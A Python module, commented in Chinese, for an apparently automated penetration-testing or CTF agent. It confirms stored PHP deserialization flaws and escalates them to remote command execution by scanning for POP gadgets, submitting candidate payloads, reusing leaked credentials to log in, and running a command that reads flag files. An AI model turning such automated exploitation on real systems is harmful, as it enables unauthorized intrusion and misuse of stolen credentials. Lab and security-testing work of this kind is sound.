# -*- coding: utf-8 -*-
"""DeserAgent（P3）：把审计树里的「存储型 sink 链」变成一条可验证任务。

只做一件事：树里存在「写入边 → 触发边」时，排一条 ``confirm_deser``，
由工具侧完成「基线 → 写入 → 回读 → 触发对比」的判定（不把 500 当证据）。
"""
from __future__ import annotations

import os
from typing import Any, Dict, List

import structlog

from .. import tree as tree_mod
from .base import BaseAgent, planner_of, session_id_of, target_of

logger = structlog.get_logger(__name__)


def _field(obj: Any, key: str, default: Any = None) -> Any:
    if isinstance(obj, dict):
        return obj.get(key, default)
    return getattr(obj, key, default)


def _existing_path(path: str) -> bool:
    try:
        return bool(path) and (os.path.isfile(path) or os.path.isdir(path))
    except OSError:
        return False


def _gadget_root(pl: Any, t: Dict[str, Any]) -> str:
    """gadget_scan 要扫的本地源码路径：审计目标/资产/树源，取第一个真实存在的。"""
    gs = _field(pl, "gadget_scan", {}) or {}
    sa = _field(pl, "source_audit", {}) or {}
    cands: List[str] = []
    if isinstance(sa, dict):
        cands.append(str(sa.get("target") or ""))
    for a in (t.get("assets") or []):
        if isinstance(a, dict) and a.get("target"):
            cands.append(str(a.get("target")))
    cands.append(str(t.get("source") or ""))
    if isinstance(gs, dict):
        cands.append(str(gs.get("root") or ""))
    cands.append(str(_field(pl, "gadget_scan_root", "") or ""))
    for c in cands:
        if _existing_path(c):
            return c
    # 兜底：资产下载通常落在临时目录
    import glob
    import tempfile

    for pat in ("www.zip", "*.zip"):
        for p in glob.glob(os.path.join(tempfile.gettempdir(), pat)):
            if _existing_path(p):
                return p
    return ""


def _login_url_for(pl: Any, trigger: str, base_hint: str = "") -> str:
    from urllib.parse import urljoin, urlsplit

    try:
        p = urlsplit(trigger or "")
        base = f"{p.scheme}://{p.netloc}" if p.netloc else ""
        if not base and base_hint:
            q = urlsplit(str(base_hint or ""))
            base = f"{q.scheme}://{q.netloc}" if q.netloc else ""
    except Exception:  # noqa: BLE001
        base = ""
    if not base:
        return ""
    cands: List[str] = []
    sa = getattr(pl, "source_audit", None) or {}
    if isinstance(sa, dict):
        for a in (sa.get("actions") or sa.get("unauth_actions") or []):
            if isinstance(a, dict):
                path = str(a.get("path") or a.get("url") or "")
                if "login" in path.lower():
                    cands.append(path)
    for f in (getattr(pl, "surface", {}) or {}).get("forms") or []:
        if isinstance(f, dict):
            act = str(f.get("action") or "")
            if "login" in act.lower():
                cands.append(act)
    # 优先 JSON 登录口（/api/login）：TP 靶场的表单登录页 /admin/login 只返回 HTML，
    # 凭据 POST 过去不会建会话；_relogin 对 /api/ 用 json_body，成功率明显更高。
    cands.sort(key=lambda c: 0 if "/api/" in c.lower() else 1)
    for c in cands:
        u = c if c.startswith("http") else urljoin(base + "/", c.lstrip("/"))
        if u.startswith(("http://", "https://")):
            return u
    return urljoin(base + "/", "api/login")


def _auth_args(pl: Any, state: Any, trigger: str, base_hint: str = "") -> Dict[str, Any]:
    """会话 + 凭据 + JSON 登录口：写入/读取都要登录态，丢了能自愈。"""
    out: Dict[str, Any] = {}
    _sess = str(getattr(pl, "auth_session", "") or "")
    if not _sess:
        for c in reversed(list(getattr(pl, "credentials", None) or [])):
            if isinstance(c, dict) and c.get("session"):
                _sess = str(c.get("session"))
                break
    if _sess:
        out["session"] = _sess
    creds = list(getattr(pl, "leaked_creds", None) or [])
    if not creds:
        creds = list(getattr(pl, "credentials", None) or [])
    cred = next((c for c in reversed(creds)
                 if isinstance(c, dict) and c.get("username")), None)
    if cred:
        out["username"] = str(cred.get("username") or "")
        out["password"] = str(cred.get("password") or "")
        lu = _login_url_for(pl, trigger,
                            base_hint or target_of(state) or "")
        if lu:
            out["login_url"] = lu
    return out


class DeserAgent(BaseAgent):
    name = "deser"
    tools = ["confirm_deser", "gadget_scan"]

    def plan(self, state: Any, *, limit: int = 0) -> List[Any]:
        pl = planner_of(state)
        sid = (session_id_of(state)
               or str(getattr(pl, "session_id", "") or "")
               or str(getattr(pl, "run_id", "") or ""))
        t = {}
        if sid:
            try:
                t = tree_mod.load(sid)
            except Exception:  # noqa: BLE001
                t = {}
        if not t and not sid:
            # 图状态里完全没有会话号时才退回 default（避免读到别的会话的旧树）
            try:
                t = tree_mod.load("default")
            except Exception:  # noqa: BLE001
                t = {}
        if not t:
            logger.info("deser_plan_skip", reason="no_tree", sid=sid or "-")
            return []
        step = tree_mod.stored_chain_step(t, target_of(state))
        if not step:
            logger.info("deser_plan_skip", reason="no_step", sid=sid or "-",
                        sinks=len(t.get("sinks") or []) if isinstance(t, dict) else 0)
            return []
        trigger = str(step.get("trigger_url") or "")
        write = str(step.get("write_url") or "")
        if not (trigger and write):
            logger.info("deser_plan_skip", reason="bad_step", step=str(step)[:120])
            return []
        # 二段式熔断：触发端已被写脏后不再规划任何写入（含 gadget 升级候选），
        # 只保留只读链（文件读取/已得回显由 root 继续）。
        if getattr(pl, "store_dirty", False):
            logger.info("deser_plan_skip", reason="store_dirty", sid=sid or "-")
            return []
        # 已确认存在反序列化：不再重复写 stdClass 探针，改为找 gadget 升级到 RCE
        findings = _field(pl, "findings", None) if pl is not None else None
        items = findings.values() if isinstance(findings, dict) else (findings or [])
        for f in items:
            vt = str(_field(f, "vuln_type", "") or "").lower()
            st = str(_field(f, "status", "") or "").upper()
            if ("deser" in vt or "反序列化" in vt) and st in ("CONFIRMED", "SURVIVED"):
                logger.info("deser_plan_skip", reason="already_confirmed", status=st)
                return self._escalation(state, pl, t, step, trigger, write)
        argv: Dict[str, Any] = {
            "url": trigger,
            "param": "",
            "write_url": write,
            "write_param": str(step.get("field") or "data"),
            "method": str(step.get("write_method") or "POST").upper(),
            "mode": "object",
            "freeze": bool(getattr(pl, "store_dirty", False)),
        }
        # 存储型链几乎都要登录态：把当前有效会话带给 confirm_deser。
        argv.update(_auth_args(pl, state, trigger, str(t.get("source") or "")))
        task = self.make_task(
            goal=f"存储型反序列化：写入 {write} 并从 {trigger} 触发验证",
            tool="confirm_deser",
            arguments=argv,
            hypothesis="源码里写入接口把请求体原样入池，读取接口对池中数据执行反序列化",
            expected="读取响应出现写入标记或反序列化错误特征；仅有状态/长度变化不算确认",
            preconditions=["write_url", "trigger_url"],
            target=trigger,
            source="subagent",
        )
        logger.info("deser_plan", stage="write_trigger", write_url=write,
                    trigger_url=trigger, field=argv["write_param"],
                    session=str(argv.get("session") or "-"),
                    auth_session=str(getattr(pl, "auth_session", "") or "-")[:40],
                    creds="yes" if argv.get("username") else "no",
                    login_url=str(argv.get("login_url") or "-")[:80])
        return [task]

    def _after_result(self, state: Any, task: Any, res: Any, out: Any) -> None:
        """gadget_scan 一跑完就并入 planner，让同一轮 activation 继续试 payload。"""
        tool = str(getattr(task, "tool", ""))
        pl = planner_of(state)
        if pl is None:
            return
        if tool == "gadget_scan":
            if not isinstance(out, dict) or not out.get("ok"):
                return
            cands = list(out.get("candidates") or [])[:20]
            pl.gadget_scan = {
                "root": str(out.get("root") or ""),
                "php_files": int(out.get("php_files") or 0),
                "total": int(out.get("total") or 0),
                "candidates": cands,
            }
            pl.gadget_scan_root = str(out.get("root") or "")
            pl.gadget_scan_requested = True
            pl.gadget_scan_attempts = 0
            logger.info("deser_gadget_ingested", root=str(out.get("root") or "")[:90],
                        total=out.get("total"), kept=len(cands))
            return
        if tool == "confirm_deser":
            # 写后熔断要立刻生效：同一 activation 里若这次写坏了基线，后面的
            # 候选不能再写（executor 的 ingest 要等整轮结束，太晚）。
            if isinstance(out, dict) and out.get("store_damaged"):
                pl.store_dirty = True
                pl.deser_write_budget = 0
                logger.warning("deser_store_dirty",
                               evidence=str(out.get("evidence") or "")[:160])
            cid = str(getattr(pl, "gadget_pending", "") or "")
            if not cid:
                return
            tried = list(getattr(pl, "gadget_tried", None) or [])
            if cid not in tried:
                tried.append(cid)
            pl.gadget_tried = tried
            pl.gadget_pending = ""
            pl.gadget_pending_emit = 0
            verdict = str((out or {}).get("verdict") or "") if isinstance(out, dict) else ""
            logger.info("deser_gadget_tried", cid=cid, verdict=verdict, tried=len(tried))

    def _escalation(self, state: Any, pl: Any, t: Dict[str, Any],
                    step: Dict[str, Any], trigger: str, write: str) -> List[Any]:
        """confirmed 之后：先扫源码找 gadget，再用候选 payload 逐个试（最多 3 个）。"""
        gs = getattr(pl, "gadget_scan", None) or {}
        cands = list(gs.get("candidates") or []) if isinstance(gs, dict) else []
        tried = list(getattr(pl, "gadget_tried", None) or [])
        if not cands:
            attempts = int(getattr(pl, "gadget_scan_attempts", 0) or 0)
            if getattr(pl, "gadget_scan_requested", False):
                # 扫描任务已经排过：结果为空说明扫过但没候选（或执行失败）。
                # 执行失败时允许再排一次，连续两次都没有候选就认命，避免死循环。
                if gs.get("root") or attempts >= 2:
                    logger.info("deser_escalate_skip", reason="no_candidate",
                                root=str(gs.get("root") or "")[:80], attempts=attempts)
                    return []
                logger.info("deser_escalate_retry", reason="scan_empty", attempts=attempts)
            root = _gadget_root(pl, t)
            if not root:
                pl.gadget_scan_requested = True
                pl.gadget_scan_attempts = 2
                logger.info("deser_escalate_skip", reason="no_source", attempts=attempts)
                return []
            pl.gadget_scan_root = root
            pl.gadget_scan_requested = True
            pl.gadget_scan_attempts = attempts + 1
            task = self.make_task(
                goal="从源码里找 POP gadget：反序列化已确认，需要升级到命令执行/文件读取",
                tool="gadget_scan",
                # 命令里带读 flag：cmd 变体的回显里会同时出现标记与 flag 内容，
                # 这样 confirmed 的同时就能拿到证据，不用再猜文件路径。
                arguments={"root": root, "limit": 8,
                           "command": "id; cat /flag 2>/dev/null; cat /flag.php 2>/dev/null"},
                hypothesis="读取端会 unserialize 存储数据；魔术方法或「读属性即调用」的"
                           "动态调用属性可控时，可把反序列化升级成命令执行",
                expected="输出候选类与可直接写入的 payload；没有候选就报告「不可升级」",
                preconditions=["source_audit"], target=target_of(state),
                source="subagent",
            )
            logger.info("deser_escalate", stage="gadget_scan", root=root[:90])
            return [task]
        budget = int(getattr(pl, "deser_write_budget", 3) or 0)
        if budget <= 0:
            logger.info("deser_escalate_skip", reason="write_frozen", tried=len(tried))
            return []
        if len(tried) >= min(3, budget):
            logger.info("deser_escalate_skip", reason="budget", tried=len(tried),
                        budget=budget)
            return []
        pending = str(getattr(pl, "gadget_pending", "") or "")
        if pending and pending not in tried:
            cand = next((c for c in cands if str(c.get("id") or "") == pending), None)
            emit = int(getattr(pl, "gadget_pending_emit", 0) or 0)
            # 计划一可能被调用两次（先排期、再规划），第一次返回的 task 不一定会执行。
            # 没执行就重新发同一候选（最多 2 次）；还不行才记成已试，换下一个。
            if cand is not None and emit < 2:
                pl.gadget_pending_emit = emit + 1
                logger.info("deser_escalate_reemit", cid=pending, emit=emit + 1)
                return [self._payload_task(state, pl, t, step, trigger, write, cand, len(tried))]
            if pending not in tried:
                tried.append(pending)
            pl.gadget_tried = tried
            pl.gadget_pending = ""
            pl.gadget_pending_emit = 0
            logger.info("deser_escalate_drop", cid=pending, emit=emit)
        def _writable(c: Dict[str, Any]) -> bool:
            """只有带 payload 的 PHP 候选能直接写；Java 候选需要外部构造器，不排写入。"""
            return bool(str(c.get("payload") or "")) and str(c.get("language") or "php") != "java"

        nxt = next((c for c in cands
                    if str(c.get("id") or "") not in tried and _writable(c)), None)
        if not nxt:
            java_only = [c for c in cands if str(c.get("language") or "") == "java"]
            logger.info("deser_escalate_skip",
                        reason="no_payload" if java_only else "all_tried",
                        tried=len(tried), java=len(java_only))
            return []
        cid = str(nxt.get("id") or "")
        pl.gadget_pending = cid
        pl.gadget_pending_emit = 1
        task = self._payload_task(state, pl, t, step, trigger, write, nxt, len(tried))
        logger.info("deser_escalate", stage="payload", gadget=str(nxt.get("class"))[:60],
                    cid=cid, tried=len(tried))
        return [task]

    def _payload_task(self, state: Any, pl: Any, t: Dict[str, Any], step: Dict[str, Any],
                      trigger: str, write: str, cand: Dict[str, Any],
                      tried_len: int) -> Any:
        argv: Dict[str, Any] = {
            "url": trigger, "param": "",
            "write_url": write,
            "write_param": str(step.get("field") or "data"),
            "method": str(step.get("write_method") or "POST").upper(),
            "mode": "object",
            "payload": str(cand.get("payload") or ""),
            "marker": str(cand.get("marker") or ""),
            "freeze": bool(getattr(pl, "store_dirty", False)),
        }
        argv.update(_auth_args(pl, state, trigger, str(t.get("source") or "")))
        return self.make_task(
            goal=f"用 gadget {cand.get('class')} 把反序列化升级成命令执行",
            tool="confirm_deser",
            arguments=argv,
            hypothesis=f"候选 {cand.get('class')} 的 {cand.get('entry')} 会走到 {cand.get('sink')}",
            expected="读取响应出现命令输出或标记；错误特征只算「可达」，不算 RCE",
            preconditions=["write_url", "trigger_url", "payload"],
            target=trigger, source="subagent",
        )
